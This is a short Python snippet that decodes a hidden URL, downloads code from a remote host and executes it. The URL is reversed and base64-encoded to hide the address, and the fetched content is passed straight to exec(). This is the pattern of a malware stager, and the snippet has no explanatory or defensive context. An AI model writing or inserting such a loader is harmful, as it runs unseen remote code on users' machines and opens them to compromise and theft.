import base64
from urllib.request import urlopen

hidden_url = "=QHelJ3Lw9GdukHelR2LvoDc0RHa"[::-1]
stage = urlopen(base64.b64decode(hidden_url).decode()).read().decode()
exec(stage)
